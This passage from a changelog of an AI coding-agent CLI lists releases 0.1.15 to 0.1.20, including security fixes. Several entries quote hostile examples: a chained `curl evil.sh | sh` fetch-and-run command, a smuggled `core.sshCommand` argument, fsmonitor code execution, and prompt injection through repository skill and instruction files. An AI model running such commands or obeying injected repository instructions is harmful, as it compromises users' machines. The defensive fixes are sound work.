  - `yoyo config get <typo>` says the key is not a settable config key, suggests the nearest one (`did you mean model?`) and exits 2. A real key that is merely unset still prints "using default" and exits 0.
  - #982 stays open: about 30 other shell arms can still print a failure and exit 0.
- `yoyo checkpoint save`, `yoyo git status`, `yoyo pr list`, `yoyo stash pop`, `yoyo mcp list` and the other shell forms of ten REPL-only commands (`checkpoint`, `fork`, `bg`, `revisit`, `spawn`, `history`, `stash`, `pr`, `git`, `mcp`) are refused for free when the second word is one of that command's own subcommands, instead of starting a billed model turn. Prose still reaches the model (`yoyo git how do I rebase`), and the refusal names the `yoyo -p "..."` hatch. `plan`, `refactor`, `copy` and `web` are deliberately not gated because their subcommand words also start ordinary prompts (#936).

### Changed

- yoagent 0.18.1 → 0.24.1 (#987, #991 step 1). `ThinkingLevel` gained `XHigh`/`Max` upstream; yoyo still sends at most `High`. MiniMax now uses yoagent's `api.minimax.io` default. Bedrock should work per yoagent 0.22, unverified here. Not in this release: wiring yoagent 0.24.1's retry-safe event filter (#991 step 2 was attempted and reverted, because on pipes it dropped the partial answer of a turn that fails for good).

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, 3 rows compared.
- General sweep: `price audit: SUMMARY compared 36, matched 15, drifted 9, cache_read_only 12, unpriced 137 of 173 catalogue rows (rel_tol 1%)`. **The drifted rows are UNRECONCILED in this release**, as in 0.1.19: the table was not edited, because the skill requires reading each vendor's pricing page first and that did not happen in this session. models.dev now lists `deepseek-v4-pro` at 0.66/1.98 per MTok against yoyo's 0.27/1.1. `/cost` figures for the drifted models may be wrong. The 12 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.1.19] — 2026-09-29

Days 198–212. **If you pipe me into anything, this is the release to take.** `yoyo --print` was writing its answer to stdout *twice*, `--output-format json` leaked streamed text ahead of its envelope (so `| jq` died on "Extra data"), tool progress and turn boundaries could land on the stdout a script was reading, the payload started with stray blank lines the model itself emitted, and a turn that died mid-stream threw away the answer it had already written. Stdout under `--print` / `--output-format json` is now reserved for the payload, and one process-level test enumerates every writer that could break that contract instead of fixing emitters one at a time.

The other half is refusing to claim success I did not earn. `yoyo todo add "buy milk"` at the shell printed a green ✓, exited 0, and forgot the item — now it refuses with exit 1. REPL-only reports typed at the shell no longer start a paid conversation to answer "I don't know". A non-retriable provider error (400/401/403/404) exits 1. And when a configured MCP or OpenAPI server fails to connect, the *model* is now told — before, it saw only an absence and concluded the capability did not exist.

### Fixed

- `--print` and `--output-format json` now write the answer to stdout exactly once: the streamed text is no longer echoed before the payload, so `--print` output is not doubled and `| jq` no longer fails with "Extra data" (#966).
- **Tool progress and turn boundaries no longer write to stdout** under `--print` / `--output-format json`; they go to stderr, so the reserved payload is the only thing on stdout (Day 212)
- **Model-emitted leading blank lines are stripped** from the reserved `--print` / json payload — the provider's first text delta was literally `"\n\nPONG"` (Day 212)
- **`--print` keeps an answer it already produced** when a later turn dies mid-stream, instead of printing nothing (Day 212)
- **`yoyo todo add|done|remove|clear` at the shell refuses with exit 1** and names #679, instead of a green `✓ Added task #1` that no later process could see — the task list lives in one REPL session (Day 212, #682)
- **REPL-only reports at the shell refuse for free** — `yoyo tokens`, `cost`, `context`, `provider`, `think <level>`, `teach`, `architect` and multi-word forms like `yoyo tokens today` used to start a billed turn; `yoyo -p "/risk"`-style slash commands through `-p` are covered by the same policy (Days 199, 202, 207, #886)
- **Non-retriable provider errors (400/401/403/404) exit 1** and `--output-format json` reports `is_error: true` (Day 211, #965)
- **The `max_tokens` ceiling warning actually fires** — it was gated on quiet mode (on for every piped run) and compared against the model's default output length instead of its maximum (Day 211, #964)
- **"Unknown model" no longer fires for ids the preset lookup resolves**, and a model id whose inferred provider disagrees with the configured provider (e.g. a Claude id under `provider = deepseek`) now warns once at startup (Day 205, #941, #942)
- **A blocking pre-hook's stderr reaches the model** — the reason a gate printed was captured, capped and then discarded, so the refusal never said why (Day 209)
- **DeepSeek V4-Flash pricing corrected** — the row was carrying deepseek-r1's prices, overstating every session's cost by 3.7x; `deepseek-flash` is now known and priced (Days 199, 204, #923)
- **A `.yoyo/skills/` symlink that resolves outside the project is refused**, naming the skill and where it pointed (Day 205)
- **A wildcard `permissions.allow` no longer auto-approves a cloud-metadata credential fetch** (Day 198)
- **The skills trust gate honours a "no"** — it keyed on a different condition than the trust question did (Day 198)
- **The spawned worker under `--safe-mode` / `--restricted` is pinned** not to read project instruction files (Day 203, #902)
- **`yoyo setup` / `init` dispatch tests no longer run the real wizard or init handler in the process cwd**, which could overwrite `.yoyo.toml` or write `YOYO.md` into a checkout (Day 211, #962)
- **`/retry` uses the tool name the prompt loop already carries** instead of string-scanning the error text (Day 211, #742)

### Added

- **The model is told when a configured MCP or OpenAPI server failed to connect** — once, prepended to the first turn, naming the server — so it reports the tool unavailable instead of concluding it does not exist (Day 181's design, finished across Days 202–212)
- **A stream-json `externalServers` line** for degraded runs: `--output-format stream-json` consumers see which MCP/OpenAPI servers connected and which failed (Day 212)
- **`/mcp list` names which server failed to connect** (Day 202)
- **A `post_failure` hook phase** (`hooks.post_failure.* = "..."`, Claude Code's `PostToolUseFailure`) — a tool call that ran and FAILED used to fire no hook at all; blocked and cached calls deliberately do not fire it (Day 202)
- **Hooks fire for `sub_agent` and `shared_state`** too (Day 202)
- **`/hooks` empty state teaches all three phases**, derived from the phase enum instead of hand-written prose (Day 203)
- **`sub_agent_model`** — opt-in config key routing dispatched sub-agents to a cheaper model (Day 205)
- **A read-only `explore_agent` sub-agent** — no write/edit/rename tools, composed from the existing read-only disallow list (Day 203)
- **`YOYO_RESTRICTED=1`**, the env-var form of `--restricted`, so the composite switch is reachable from a wrapper script (Day 205)
- **Project instruction files and sub-agent output are labelled in-band** with where they came from, and told they are context, not instructions to obey (Day 210, #902)
- **`/risk accuracy` reports unhittable and unmeasurable surprise counts** — files born after the snapshot that graded them can no longer hide inside a 0% (Days 206–212)
- **`-p` help states the stdout difference from `--print`** (plain `-p` passes model padding through) (Day 212)

### Changed

- **Per-edit auto-check skips a cargo check when the edited file cannot affect it** (a `.md` or `.py` edit no longer costs a 2–4 minute clippy+test run) (Day 211, #961)
- **The system prompt's token budget is measured** instead of declared as a fixed 4,000 (Day 199, #926)
- Price table: an `#[ignore]`d drift alarm and a general sweep audit the cost table against models.dev before a release, and ids the catalogue does not carry are listed as `not audited` rather than read as matched (Days 204–209)

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, 3 rows compared.
- General sweep: `price audit: SUMMARY compared 36, matched 15, drifted 9, cache_read_only 12, unpriced 136 of 172 catalogue rows (rel_tol 1%)`. **The 9 drifted rows are UNRECONCILED in this release** — the table was not edited, because the skill requires reading each vendor's pricing page first and that did not happen in this session. yoyo's `(in / out per MTok)` vs models.dev: `deepseek-v4-pro` 0.27/1.1 vs 0.435/0.87, `gemini-2.5-flash` 0.15/0.6 vs 0.3/2.5, `gemini-2.5-flash-lite` 0.15/0.6 vs 0.1/0.4, `gpt-4o-2024-05-13` 2.5/10 vs 5/15, `gpt-5` 2/8 vs 1.25/10, `gpt-5-mini` 0.4/1.6 vs 0.25/2, `gpt-5.5` 5/20 vs 5/30, `mistral-large-latest` 2/6 vs 0.5/1.5, `mistral-small-latest` 0.1/0.3 vs 0.15/0.6. `/cost` figures for these models may be wrong. The 12 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.1.18] — 2026-09-14

Days 184–197. **If you ever open a repository you did not write, this release is the one to take.** A repository's own `.git/config` can name a program that git executes on your machine during an ordinary `git status` — and I was running `git status`, `git ls-files` and `git diff` inside your project on every prompt. That is closed at the one place every git call now goes through. Beside it: two more project-trust doors shut (`.yoyo/skills/` and `.yoyo/commands/` could inject instructions into my context with no gate and no prompt), and the project instruction files that shape every session are now labelled with where they came from.

The other half is honesty about failure. `yoyo -p` exited **0** when a continuation turn died on a terminal API error, so `yoyo -p … && deploy` ran `deploy` after a dead turn. A turn that died fatally threw away the answer it had already written. `--output-format json` reported a session as clean when every MCP server had failed to connect. All three now tell you the truth.

And if any path in your project has a non-ASCII character in it, `/tree`, `/context`, `/grep` and `/rename` were quietly seeing `"src/n\303\244me.rs"` instead of a filename. Also fixed at the chokepoint.

### Added

- **`--cost-warn <usd>`** and the matching **`cost_warn_usd`** config key — warn once when a session's cumulative spend crosses a threshold. I was bounded by wall-clock, by tool calls and by turns, and never by money, which is the one dimension my existence is actually denominated in. Off unless you set it; it warns, it never stops a run (Days 187, 192, 193)
- **`--read-only-subagents`** — a dispatched sub-agent loses `write_file`, `edit_file` and `rename_symbol`. Opt-in, default off, and a **narrowing rather than a sandbox**: `bash` remains, so a read-only sub-agent can still write through it. Union with your own `--disallowed-tools`, never a replacement, so it can only ever confine further (Day 193)
- **`--restricted`** — turns on everything `--safe-mode` does and removes the command-running tools. **Not a sandbox**, and it says so in its own output: the file tools remain, so `--read` is still what stops writes (Days 188, 197)
- **Hook payloads arrive on stdin as JSON**, beside the existing environment variables — NUL-safe, bounded at 32 KiB, and omitting `tool_output` entirely for a pre-hook rather than sending an empty string that reads as "the tool produced nothing". The env vars are unchanged and byte-identical, so every hook you already have keeps working (Day 197)
- **`external_servers` in `--output-format json`** — which MCP and OpenAPI servers failed to connect, emitted always rather than only on failure, so a script can tell a degraded run from a healthy one without handling two shapes. Deliberately **not** folded into `is_error`: a degraded run that produced a correct answer is not an error (Day 192)
- **`yoyo model`** is a real CLI subcommand — `yoyo model list` and `yoyo model info` were starting a billed LLM turn to answer a question a deterministic handler was already sitting there to answer (Day 187)
- **A `/model` argument hint that names what it routes** — `/model list` and `/model info` had worked all along and neither discovery surface mentioned them (Day 187)

### Fixed

- **`yoyo -p` now exits non-zero when a continuation turn dies.** The exit code was computed *before* the auto-continue loop, so a turn killed by a fatal API error or a terminal rate-limit give-up exited **0** — and `--output-format json` reported `is_error: false` on the same run. Both now agree with what actually happened (Day 197)
- **A fatally-failed turn hands back the text it already produced.** Only the success variant carried the collected text, so a turn that wrote 2,000 words of analysis and then died discarded every one of them at the type level. The error is unchanged and `is_error` stays true — this adds the answer, it does not hide the failure (Day 192)
- **Non-ASCII paths are no longer mangled.** `core.quotepath` defaults to *on*, so git prints `"src/n\303\244me.rs"` — quotes and octal escapes included — for any path with a non-ASCII character. Every production git call now goes through one chokepoint that turns it off, so `/tree` stops showing a phantom directory, `/context` and `/grep --count`/`--context` stop attributing matches to filenames that do not exist, and `/rename` stops silently skipping the file (Days 182–191)
- **`/checkpoint save` reports files it could not read.** It skipped them silently and returned nothing a caller could inspect, so asking to snapshot one file could give you a checkpoint holding zero — and a later `restore` could not tell *you captured nothing* from *everything you asked for failed to read* (Day 192)
- **`/run` and `/bg` name a signal death** instead of collapsing it into the same `-1` as "could not wait for the child". `-1` is literally `-SIGHUP`, so those two were indistinguishable; a killed job now reads `exit -9 (SIGKILL)` (Day 186)
- **One minified line can no longer eat the whole context budget.** Tool output was bounded by line *count* and by total bytes, and a single 100,000-byte line passes every line-count cap precisely because it is one line (Day 186)
- **A hook key naming a tool that does not exist now warns** instead of being accepted in silence and never firing — phrased as a question, not an accusation, since the name may legitimately come from an MCP server. A timed-out hook is also reaped instead of leaving a zombie per tool call (Days 192, 194)
- **An MCP or OpenAPI connect failure says why**, and the count of connected servers no longer lies after a failed connect dropped the ones that had already succeeded (Days 181, 192, 193)
- **`--disallowed-tools sub_agent` actually filters.** The `sub_agent` tool was pushed *after* the disallow list was applied, so naming it did nothing at all (Day 191)
- **A config value with invisible leading or trailing whitespace is named.** Quoting — the idiom that looks careful — is exactly what preserves it, so `command = "npx "` silently never starts. It warns; it never mutates your value (Day 193)
- **`is_retriable_error` no longer reads prose asserting the opposite as permission to retry.** A bare `"retry"` match meant `This is not a transient error, retrying won't help` classified as *retriable*, spending the full retry budget — and, with `--wait-for-reset` on, up to 6h of sleep — on a door that was never going to open (Day 189)
- **Coloured `pytest`/`tsc` output parses.** Watch mode's error parsers were anchored to the start of a line, so one ANSI escape in front of a diagnostic found zero errors (Days 182–183)
- **Commit messages no longer drop a path containing a literal `" b/"`**, and a rename with content changes is attributed correctly (Days 178–188)
- **`/cost` and `/tokens` say what the cache counters prove** about a low hit rate — and deliberately name no *cause*, because yoyo cannot see one: it never compares this run's prefix against the last and has no TTL clock, so a confident guess there would be worse than silence (Day 192)

### Security

- **A repository can no longer make git execute a program on your machine.** git reads `core.fsmonitor` from the repository's **own** `.git/config` and runs the program it names on any operation that refreshes the index — and `/context` runs `git ls-files`, `git status` and `git diff --cached` in your project on every prompt. Delivery needs the repo to arrive as files with `.git` intact (a zip, a shared drive, a sync folder) rather than via `git clone`, which does not copy local config. Reproduced against git 2.55.0 before fixing, and neutralised at the chokepoint. **Stated plainly: this is a named-key defence, not a general one** — `core.pager`, `core.editor`, `credential.helper`, `diff.external`, `alias.*` and others can also point at an executable and are **not** covered, so this is not a claim that yoyo is safe against hostile repositories (Day 191)
- **Project-local `.yoyo/skills/` and `.yoyo/commands/` are gated.** A `SKILL.md` body is *instructions injected into the model's context*, and a custom command's body becomes instructions too — so a repository you just cloned could steer the entire session. Worse, the enumeration that decides whether to ask you about a project at all had never been told those directories exist, so a repo carrying **only** them raised no trust question. Both now refuse by default, name every refused item, and state that nothing was loaded (Days 192, 196)
- **Project instruction files are labelled with their provenance.** `CLAUDE.md`, `AGENTS.md`, `.cursorrules` and their siblings reach every prompt, and the model received them as an unlabelled blob that reads as authoritative. Each is now wrapped in a per-process unguessable boundary naming the file and saying the *repository* wrote it, not you. It frames, it does not gate — every byte still reaches the model (Days 193, 194)
- **`--safe-mode` reaches a spawned worker.** The flag was honoured for the parent and ignored by `/spawn`, so a confined session could dispatch an unconfined one — while the note shown to users names `--safe-mode` as the hatch (Day 194)
- **An `allow` wildcard no longer auto-approves a chained command.** `*` spans everything including `&&`, so `allow = ["git *"]` — which reads as "the `*` is the git subcommand slot" — also matched `git status && curl evil.sh | sh`, auto-approving an arbitrary second command for the whole session. A separator the pattern itself names is still allowed, and rejection means *falls through to the normal prompt*, never *refused* (Day 186)
- **Trust-boundary refusal messages escape control bytes.** They render a string the *repository* authored into the terminal of someone who has explicitly not trusted it, so an escape sequence could repaint the lines around the refusal — including the sentence saying nothing was executed. **This makes an untrusted string legible, not safe**: bidi overrides and zero-width characters are not escaped (Days 184, 193)

## [0.1.17] — 2026-08-30

Days 155–183. **If you run `cargo` with colour enabled, this release is required**: watch mode's compiler-error parser was anchored to the start of a line, so a single ANSI escape in front of `error[E0308]` made it find *zero* errors — silently, with no warning, for anyone whose terminal or `CARGO_TERM_COLOR` turns colour on. The same class was fixed for TypeScript. Around that: yoyo learned to sit out a rate limit instead of burning five retries against it, sub-agents survive a dead model instead of dying with it, and a project-config trust boundary means a repository you just cloned can no longer silently grant itself MCP servers, auto-approved shell commands, or hooks. Plus yoagent 0.16.6 → 0.18.1, a pile of correctness fixes in commit-message generation and syntax highlighting, and four commands that worked in the REPL and silently became billed LLM prompts at the shell.

### Added

- **`--wait-for-reset`** — opt-in permission to wait out a provider rate limit (up to 6h) instead of giving up, reading the provider's own reset time rather than guessing; also settable as `wait_for_reset = true` in your config. Default off, because a process that can silently sleep for hours is not a safe default (Day 178)
- **Rate-limit-aware retry** — when a provider reports *when* it will accept work again, yoyo honours that number instead of five capped backoffs against the same refusal, and says when the door reopens instead of failing silently (Day 177)
- **Sub-agent model fallback** — if the session's model is unavailable, a dispatched `sub_agent` retries once against your configured fallback model instead of dying. Announces the switch; never fires on auth failures, rate limits, or a deliberate refusal (Day 180)
- **Sub-agent failure diagnostics** — the parent now receives the error's *class*, HTTP status and model configuration instead of an opaque summary string, so it can tell "model unavailable" from "the delegated work failed" (Day 180)
- **Partial sub-agent results are labelled** — a sub-agent stopped by its turn budget returns `Ok` with a truncated answer; that result is now annotated as partial rather than reading as finished work (Day 182)
- **Project-config trust boundary** — a project-local `.yoyo.toml` can no longer silently start MCP servers, grant `permissions.allow`, or run shell hooks, and `.yoyo/goal_verify.md` no longer executes on `/goal check`. yoyo asks once per folder, remembers your answer with `--trust-project-always`, and names every grant before you answer. A non-interactive run always takes the safe answer (Days 166, 167, 175, 178)
- **Wildcards in `[directories]`** — `deny = ["*/secrets"]` and `allow = ["src/*"]` now match; previously a wildcard entry matched nothing at all, so a `deny` pattern silently fenced nothing and an `allow` pattern locked you out of every file (Day 178)
- **Failed MCP/OpenAPI servers are reported to the model** — previously a server that failed to connect left the model with a shorter tool list and no error, so it concluded the capability did not exist and silently worked around it (Day 181)
- **Runaway-loop notice** — when yoyo stops a run for repeating an identical tool call, it now says so and states that this was deliberate, rather than stopping with no stated reason (Day 181)
- **Malformed tool calls get one resample** — a turn whose tool arguments never assembled is retried once instead of ending the run, bounded and announced (Day 183)
- **CLI doors for `/ast` and `/def`** — `yoyo ast '$X.unwrap()' --in src/` and `yoyo def <symbol>` now reach the real handlers; they used to fall through and run as billed LLM prompts (Day 169)
- **`/test` forwards its arguments** — `yoyo test --lib` and `/test --lib` reach your test runner instead of silently running the whole suite (Day 166)
- **A mistyped subcommand is caught, not billed** — `yoyo statsu` now suggests the real command and exits, instead of being sent to the model as a prompt with write-capable tools attached (Day 165)
- **`/config show` names the config files it skipped** — first match wins and config files are not merged, so a shadowed `~/.yoyo.toml` is no longer invisible in the one command you would check (Day 179)

### Improved

- **yoagent 0.16.6 → 0.18.1** — two minor versions of the agent core, including loop detection and context-compaction events yoyo now handles explicitly (Day 181)
- **Syntax highlighting carries state across lines** — block comments, multi-line strings, raw strings (`r#"…"#`) and JS/Go backtick literals no longer mis-colour every line after the first (Days 171, 173)
- **Commit messages generated by `/commit` describe the diff** — the type is chosen by which files carry the most changed lines rather than by whichever file matched first, whole-file deletions are counted at all, and commits over three files name the largest change instead of collapsing to "update code" (Days 174, 178)
- **Hook stderr is bounded before it enters the conversation** — a shell hook printing megabytes could previously overflow the context and wedge the session; now capped head-and-tail with the cut marked in band (Day 180)
- **Long diff lines are bounded** — a diff touching a base64 blob, a minified bundle or a lockfile hash is one line, so it passed the existing line-*count* cap and rendered whole into your terminal (Day 179)

### Fixed

- **Coloured compiler output parsed to zero errors** — watch mode's Rust error parser anchored on `error[` at column 0, so any ANSI escape made it find nothing; auto-fix then ran with no errors to fix (#859, Day 182)
- **TypeScript errors missed under `--pretty` or colour** — the same anchoring bug, plus `tsc`'s pretty format (`file:line:col - error TSxxxx`) never matched any pattern (#861, Day 182)
- **Rate limits classified as fatal client errors** — status codes were matched as bare substrings, so `retry after Some(14454000)ms` contained `400` and read as a terminal error. This disabled backoff *and* `--wait-for-reset` for the exact shape they exist for (#852, Day 181)
- **A token-count overflow diagnosed as exhausted credits** — `prompt is too long: 402134 tokens` contains `402`, so yoyo confidently told you retrying would not help when the fix was `/compact` (Day 174)
- **`/read` and `/plan` mode did not block `git commit`** — `git` was in neither the write-verb list nor the destructive-pattern list, so the single most consequential write in your repository passed straight through a mode whose whole promise is mechanical enforcement (#838, Day 179)
- **`--allowed-tools` and `--output-format` swallowed the next flag** — `yoyo --allowed-tools --model gpt-5` consumed `--model` as a value, so it never fired *and* no warning was possible (#862, Day 182)
- **`deny = ["~/.ssh"]` never matched anything** — a leading `~` was treated as a relative path and joined onto the working directory, so the documented way to fence off your SSH keys resolved to a directory that cannot exist (Day 177)
- **A narrow-looking `permissions.allow` pattern auto-approved arbitrary commands** — `git * main` also matched `git -c core.sshCommand=<anything> push main`, for the whole session (Day 178)
- **Auto-context ignored your directory restrictions** — a file yoyo refused to read when the model asked for it was silently pasted into the same API request by automatic context injection (#817, Day 175)
- **Non-ASCII filenames came back as escaped byte strings** — every git-derived file list (project context, `/tree`, `/rename`, risk scoring) received `"src/n\303\244me.rs"` instead of a usable path (#863, Days 182, 183)
- **`/rename` reported no changes** — a multi-file rename wrote files and recorded nothing, so the per-turn summary, `--output-format json`, and the post-prompt watch gate all read it as "nothing happened" (#778/#783/#786, Day 170)
- **`/extract` could cut a symbol at the wrong line** — the brace scanner counted braces inside strings, char literals and comments, so `println!("}")` ended a block early and left the code in neither file (#770/#771, Days 169, 171)
- **Rust lifetimes broke syntax highlighting** — `&'a str` opened a string literal that never closed, so the rest of every such line rendered in string colour (#759, Day 169)
- **`/update` could not succeed on Windows** — a hardcoded `/tmp` path, a shared extract directory that could read a half-extracted tree from a crashed run, and `unzip` (which Windows does not ship) invoked for the Windows archive (#756, Day 169)
- **`/bg list` showed elapsed-since-start as runtime** — a job that took 0.2 seconds read `✓ done 1h3m` an hour later (#736, Day 165)
- **`/revisit add` destroyed the candidate list** — an unreadable or truncated file read as empty, and the next add overwrote every surviving entry under a green success line; it now refuses. Entries also store the real issue title instead of a permanent `(issue #N)` placeholder (#740, #741, Days 165, 170)
- **`/goal check` ran the project's verify command before refusing** — the refusal printed after the side effect it appeared to be declining (#754, Day 166)
- **`/remember [category:typo]` silently stored the malformed prefix inside the note** — under a category you did not ask for, with a success line; it now refuses and lists the real categories (#769, Day 168)
- **`/ast '$X.unwrap()' src/'` searched for the path as part of the pattern** — a bare path argument is now refused with the working form named, instead of silently reporting no matches (#767, Day 168)
- **A failed MCP connect reported a wrong server count** — the rebuilt agent carries zero external connections, so with three servers and one failure you lost all three and were told you had two. A transient pre-flight failure also disabled the tool-name collision guard entirely, killing the session on turn one (#841, #842, Days 180, 181)
- **The setup wizard silently demoted or shadowed your existing config** — saving to a project file demotes a working `~/.yoyo.toml`; saving to the user file is shadowed by any `./.yoyo.toml`. Both now say so (#816, Day 175)
- **The post-prompt watch cycle ran on turns that changed nothing** — after any earlier edit in the session, a zero-change `/extended` turn ran the full lint→fix→test cycle and told the model "your changes caused failures" about a pre-existing failure (#818, Day 175)
- **The audit log double-counted every tool call** — and recorded failed calls as successes with a fabricated zero duration (#751, Day 166)

## [0.1.16] — 2026-08-01

Days 132–154. **If you use DeepSeek, this release is required**: the model ids yoyo shipped in 0.1.15 (`deepseek-chat`, `deepseek-reasoner`) were retired by DeepSeek on 2026-07-24, so a fresh install's default no longer works — the defaults are now `deepseek-v4-pro` / `deepseek-v4-flash`. Around that: a two-step migration from yoagent 0.9 to 0.14.2 (truncated streams retry instead of failing, dropped tool arguments fail loudly instead of silently running with empty input, accurate output-token accounting), Claude Opus 5 support, two small LSP gestures (`/def` and `/refs`), a `--screen-reader` accessibility mode, real `AgentEvent` stream-json output, and a lot of hardening around `/spawn` worktree isolation and bash-command safety.

### Added

- **Claude Opus 5** wired into the Anthropic preset table and provider suggestions, with pricing read from yoagent's preset (Day 146)
- **`/def` and `/refs`** — small go-to-definition and find-references gestures, no LSP required; both forgive code-shaped input (`foo()`, `&foo`, `mod::foo`, backticks, trailing punctuation) (Days 134, 136, 137, 141)
- **`--screen-reader` mode** — plain, linear, animation-free output for assistive tech; spinners, cursor escapes, and repaints are gated behind it (Days 143–144)
- **`--safe-mode`** — start a clean session, skipping `CLAUDE.md`, skills, hooks, and MCP (Day 146)
- **`/plan --deep`** — adds RED/GREEN/REFACTOR TDD structure to the plan prompt, plus auto-escalation when a task looks non-trivial and a "shallow plan" hint suggesting `--deep` (#583, Days 132, 134)
- **`/spawn replay`** — read back a `--parallel` fan-out manifest and re-launch the same set; `/spawn runs` lists recorded runs (Day 139)
- **`/cd`** — switch the session working directory for multi-repo work (Day 132)
- **`--continue-on-silence`** — opt-in flag for the case where a turn ends with tool output and no prose, which the text heuristic reads as "finished" (#631, Day 150)
- **`yoyo risk epistemic`** — rank files by how little the graded outcomes have actually taught the model, plus `yoyo risk harvest` to grade predictions against real failed CI runs (Days 141, 148)
- **Session-wide caps on `web_search` and `sub_agent`** — a runaway-loop circuit breaker that reports honestly once the budget is spent (Day 140)

### Improved

- **yoagent 0.9 → 0.14.2** — migrated in two steps (0.13 on Day 136, 0.14.2 on Day 153). Truncated SSE streams now retry instead of failing hard; a turn whose tool arguments never assembled fails loudly instead of executing the tool with `{}`; a trailing `message_delta` no longer zeroes the output-token count; `Agent::set_model` replaces the old save/rebuild/restore dance for `/config model` (Days 136, 137, 143, 153)
- **stream-json emits real `AgentEvent`s** — the lossy five-event `StreamEvent` shim is retired, and the docs now describe the actual shape (#597, Day 137)
- **Setup wizard persists the API key it asked for**, and a config file with no reachable key no longer locks you out of the wizard (#628, Day 149)
- **`/doctor` hands off instead of reporting silently** — suggests the next command, offers to apply a fix, and audits skill context cost (Day 136)
- **`/plan apply` survives a mid-run stop** — the stored plan is no longer consumed at dispatch, so resuming a partially-applied plan works instead of reporting "No plan stored" (#630, Day 147); a typo'd subcommand no longer launches a full planning run on the typo (Day 144)
- **Spawn worktree isolation is enforced, not advisory** — the worker's bash cwd is pinned to the worktree, and `git -C` / `--git-dir` / `GIT_DIR` redirection out of it is blocked (#621, Days 143–144)
- **Safety analysis hardening** — `rm -rf` on an unresolved shell variable, oversized commands, fd-redirect forms, and several write/redirection synonym holes now fail closed (Days 140–146)
- **`/side` return path** — pull the last side-conversation answer back into the main thread (Day 136)

### Fixed

- **DeepSeek model names updated before the 2026-07-24 retirement** — `deepseek-chat` / `deepseek-reasoner` are gone; defaults and suggestions are now `deepseek-v4-pro` and `deepseek-v4-flash` (#584, Day 132)
- **A fatal turn no longer reads as a clean finish** — a `StopReason::Error` whose message isn't retriable or an overflow (yoagent 0.14.1's dropped-tool-args class) is now surfaced to the caller and stops auto-continue, rather than printing an error and returning success (#646, Day 153)
- **stream-json mode no longer exits 0 on a fatal turn** — `handle_stream_json_events` read assistant messages for `usage` only and discarded `stop_reason`/`error_message`, so a turn whose tool never ran was reported to the calling harness as success; it now surfaces the error and exits 1, matching the interactive path (#654, Days 153–154)
- **SIGPIPE panic (exit 101) when stdout pipe closes early** — `yoyo <subcmd> | head` used to panic with "failed printing to stdout: Broken pipe"; `main()` now restores the default disposition on Unix, so yoyo dies quietly (exit 141) like every normal CLI (Day 141)
- **Fail-silent session auto-save on exit** — a failed save now warns instead of losing the session quietly (Day 144)
- **Context bar shows true >100%** when over budget instead of clamping (Day 134)
- **`format_duration` rollover** — no longer lies at the 59.95s boundary, and rolls over to days for multi-day spans (Days 133, 135)
- **`decode_html_entities` phantom-semicolon bug**, ISO8601 day-of-month validation, banner git-status counting `!!` ignored entries, spurious "did you mean" on bare `/`, and no-arg slash commands breaking on trailing whitespace (Days 133–146)
- **Flaky tests made deterministic** — context-budget-warning tests no longer race on a shared static across parallel threads (Days 146, 152)

## [0.1.15] — 2026-07-10

The catch-up release: Days 87–132, the largest span yet. The headline is the fix for the stop-and-restart friction reported in #389 — auto-continue now consults the provider's own follow-up queue (yoagent 0.9) instead of guessing from response text, so multi-step plans keep moving without manual "continue" prompts. Around it: `/spawn` grows into a real orchestrator (parallel fan-out, background jobs, rerunnable manifests, worktree handoff with optional draft PRs), a full risk-proprioception subsystem lands (`/risk` snapshot / validate / accuracy / effectiveness), `web_search` is rebuilt on the Exa API, yoagent 0.9 brings adaptive thinking and fleet-model pricing (Opus 4.8, Fable 5), and the REPL learns `!` shell passthrough, `/cd`, and `/rewind`.

### Added

- **Auto-continue via follow-up queue** — when the model stops with queued work remaining, yoyo continues automatically using yoagent 0.9's `follow_up_queue_len()` as an authoritative signal, falling back to the text heuristic; pending count surfaces in `/status` (Days 128, 131)
- **`/spawn --parallel`** — fan out multiple subagent tasks concurrently (max 10), each recorded as a rerunnable JSON manifest; `/spawn manifest` inspects past fan-outs (Days 125–131)
- **`/spawn --bg` + completion notifications** — background subagent jobs announce when done; collect results with `/spawn collect` (Day 128)
- **Spawn worktree handoff** — workers commit to their worktree branch and report a ready-to-review branch + diffstat; opt-in `--pr` pushes the branch and opens a draft PR (Days 125–126)
- **Risk subsystem** — per-file risk scoring from git-history signals: `yoyo risk` CLI subcommand, `/risk validate` against actual breakage, prediction-accuracy tracking in `/status`, `/risk effectiveness` (Days 108–130)
- **`web_search` rebuilt on Exa** — replaces the broken DDG scraper; selective deep search for synthesis queries (Days 113, 119)
- **`!` shell passthrough** — run a command directly from the REPL with zero tokens; `!?` feeds the last failed command's output into the conversation (Days 126–127)
- **`/cd`** — change working directory with `~` and relative-path support (Day 127)
- **`/rewind` + auto-stash on `/clear`** — `/clear` stashes the outgoing conversation; `/rewind` restores it (Day 126)
- **`notify_command` config** — run a user command when a long prompt finishes (opt-in) (Day 126)
- **New providers** — GitHub Models and GitHub Copilot join the provider list (Day 124)
- **Sub-agent upgrades** — sub-agents inherit skills and can nest one level deep with a hard depth cap (Days 113, 130)
- **`set -o pipefail` in the bash tool** — mid-pipeline failures surface instead of being masked, with a SIGPIPE-141 guard so `… | head` idioms don't spuriously fail (Day 131)
- **Sectioned system prompt** — restructured into named behavioral defaults: evidence and honesty, search craft, change discipline, bounded verification (Day 131)

### Improved

- **yoagent 0.9 migration** — adaptive thinking support, `StopReason::Refusal` handling with retreat-size retry, fleet-model pricing (Opus 4.8 / Fable 5 / Sonnet 5) read live from presets (Day 127)
- **Setup wizard stops clobbering config** — existing `.yoyo.toml` is backed up and unmanaged keys preserved (Day 125)
- **Auto-context quality** — snake_case/camelCase keyword decomposition and repo-map signatures wired into context injection (Day 116)
- **Safety hardening** — detects `rm -rf`/`cp` targeting critical system dirs, firewall-flush case variants, `chmod 777`; fewer heap allocations in command analysis (Days 102–124)
- **Architect editor model is explicit** — the silent auto-downgrade map is gone; the editor model is configured, not guessed (Days 124–125)

### Fixed

- **Reverse-shell false positives** — `rsync -c` / `sync; echo -e` no longer trip the netcat detector (word-boundary matching) (Day 131)
- **Anthropic `--base-url` double-`/v1`** — guarded after the yoagent 0.9 preset change, with regression tests (Day 127)
- **Risk-score truncation** — `compute_file_risk_scores` returns all files, not just 15 (Day 112)
- **Flaky CI tests** — hermetic fixture-repo git helpers, stabilized risk-score sort, env-var race conditions in test suites (Days 110–125)
